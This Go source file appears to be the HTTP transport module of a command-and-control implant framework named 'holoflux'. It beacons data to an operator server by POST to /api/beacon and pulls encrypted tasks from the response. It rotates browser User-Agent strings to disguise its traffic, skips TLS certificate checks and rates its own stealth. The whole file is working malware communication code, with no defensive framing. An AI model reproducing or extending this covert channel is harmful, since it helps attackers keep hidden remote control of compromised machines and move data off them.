package http

import (
	"bytes"
	"crypto/tls"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"sync"
	"time"

	"holoflux/core"
)

func init() {
	core.RegisterTransport(&HTTPTransport{})
}

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
}

// HTTPTransport implements core.Transport over HTTPS.
// Beacon data is POST'd as application/octet-stream; tasks come back in the response body.
type HTTPTransport struct {
	server  string
	client  *http.Client
	recvBuf []byte
	mu      sync.Mutex
	alive   bool
}

func (t *HTTPTransport) Name() string    { return "http" }
func (t *HTTPTransport) Stealth() int    { return 4 }
func (t *HTTPTransport) Bandwidth() int  { return 1_000_000 } // ~1 MB/s estimate
func (t *HTTPTransport) IsAlive() bool   { return t.alive }

func (t *HTTPTransport) Connect(server string) error {
	t.server = server
	t.client = &http.Client{
		Timeout: 30 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{
				InsecureSkipVerify: true, // operator controls the cert
			},
			MaxIdleConns:       5,
			IdleConnTimeout:    90 * time.Second,
			DisableCompression: true,
		},
	}
	t.alive = true
	return nil
}

func (t *HTTPTransport) Send(data []byte) error {
	t.mu.Lock()
	defer t.mu.Unlock()

	url := fmt.Sprintf("%s/api/beacon", t.server)
	req, err := http.NewRequest("POST", url, bytes.NewReader(data))
	if err != nil {
		return err
	}

	// Mimic normal browser traffic
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("User-Agent", userAgents[rand.Intn(len(userAgents))])
	req.Header.Set("Accept", "application/octet-stream")

	resp, err := t.client.Do(req)
	if err != nil {
		t.alive = false
		return fmt.Errorf("http send: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		t.alive = false
		return fmt.Errorf("http send: status %d", resp.StatusCode)
	}

	// Server response body contains task data (encrypted)
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return fmt.Errorf("http recv body: %w", err)
	}
	t.recvBuf = body
	t.alive = true
	return nil
}

func (t *HTTPTransport) Recv() ([]byte, error) {
	t.mu.Lock()
	defer t.mu.Unlock()

	if len(t.recvBuf) == 0 {
		return []byte{}, nil
	}
	data := t.recvBuf
	t.recvBuf = nil
	return data, nil
}

func (t *HTTPTransport) Close() error {
	t.alive = false
	t.client.CloseIdleConnections()
	return nil
}
